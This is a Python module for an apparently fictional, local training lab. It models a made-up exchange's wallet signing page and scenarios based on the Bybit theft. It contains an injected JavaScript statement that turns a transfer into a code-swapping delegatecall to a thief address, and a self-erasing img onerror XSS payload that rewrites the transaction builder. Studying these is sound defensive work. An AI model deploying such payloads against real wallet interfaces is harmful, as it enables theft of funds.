"""A made-up exchange, its made-up wallet provider, and the ways the lab attacks them.

Everything is fictional and local. The addresses are hashes of words, so nobody owns
them, and no transaction is ever sent to a blockchain.
"""
from dataclasses import dataclass, field

from eth_utils import keccak, to_checksum_address

ORIGIN = "http://wallet.tillkey.example"


def address(words):
    return to_checksum_address(keccak(text=words)[-20:])


WALLET, DAILY, SUPPLIER = address("lab cold wallet"), address("lab daily wallet"), address("lab supplier")
THIEF, THIEF_CODE = address("lab thief"), address("lab thief code")
BALANCE_WEI = 40_000 * 10**18
RULES = {
    "wallet": WALLET, "chain_id": 11155111,  # Sepolia, a test network
    "recipients": {DAILY: "Larkfield daily wallet", SUPPLIER: "Brightwater Hosting"},
    "limit_wei": str(500 * 10**18),
}
TRANSFER = {"wallet": "Larkfield Exchange cold wallet", "name": "Larkfield daily wallet", "address": DAILY,
            "wei": str(120 * 10**18), "nonce": "71", "note": "Weekly top-up"}

# Same trick as the real theft: a routine transfer becomes a call that swaps the wallet's own code.
HIJACK = (f'{{ to: "{THIEF_CODE}", value: "0", operation: "1", '
          f'data: "0xa9059cbb{THIEF[2:].lower():0>64}{0:064x}" }}')
CALL = "  const transaction = buildTransaction(transfer);\n"
HIDDEN = CALL + (f'  if (transfer.wallet === "{TRANSFER["wallet"]}") '
                 f"Object.assign(transaction, {HIJACK});\n")
SELF_ERASING = ("<img src=x onerror='const real = buildTransaction; "
                f"buildTransaction = t => Object.assign(real(t), {HIJACK}); this.remove()'>")


@dataclass
class Attack:
    title: str
    story: str
    edit: tuple = ()                 # (old, new) text in wallet.js
    only_this_browser: bool = False  # everyone else is sent the clean file
    transfer: dict = field(default_factory=dict)
    swap_original: bool = False
    expected: bool = False           # should a signature be released?


ATTACKS = {
    "normal": Attack("Normal transfer", "Nothing is wrong. Larkfield moves 120 ETH to its own daily wallet.", expected=True),
    "hidden-code": Attack(
        "Hidden code, as at Bybit",
        "Attackers broke into the wallet provider and added one statement to its real page. "
        "It activates only for Larkfield's wallet.",
        edit=(CALL, HIDDEN)),
    "one-target": Attack(
        "Only this victim gets the bad code",
        "The server sends the bad file to Larkfield's browser and the clean file to anyone who checks the site.",
        edit=(CALL, HIDDEN), only_this_browser=True),
    "self-erasing": Attack(
        "Code that erases itself",
        "Every file is clean. The attack hides in the transfer's note, runs through a bug in the page, "
        "and then deletes itself.",
        transfer={"note": "Weekly top-up" + SELF_ERASING}),
    "swapped-original": Attack(
        "The trusted original is swapped too",
        "The attackers also got into the vault and replaced the original with their version, so the two match.",
        edit=(CALL, HIDDEN), swap_original=True),
    "changed-address": Attack(
        "Clean code, changed address",
        "The page's code is untouched. The attackers changed the saved address behind the daily wallet's name.",
        transfer={"address": THIEF}),
    "harmless-update": Attack(
        "Harmless update, not reviewed yet",
        "The wallet provider changed a button message. Nobody at Larkfield has reviewed the new version.",
        edit=('"Signed"', '"Signed, thank you"')),
    "approved-thief": Attack(
        "The one it misses",
        "Weeks ago a scammer posed as a supplier, and staff added the scammer's address to the approved list.",
        transfer={"name": "Brightwater Hosting", "address": SUPPLIER, "wei": str(85 * 10**18), "note": "Invoice 2291"},
        expected=True),
}


def outcome(transaction):
    """What a signature for this transaction would do to the made-up wallet."""
    if transaction["operation"] == "1":
        return {"left_wei": "0", "text": "The thief controls the wallet and takes everything"}
    left = str(BALANCE_WEI - int(transaction["value"]))
    return {"left_wei": left, "text": "The money goes to " + {
        DAILY: "Larkfield's daily wallet", THIEF: "the thief", SUPPLIER: "the scammer"}[transaction["to"]]}
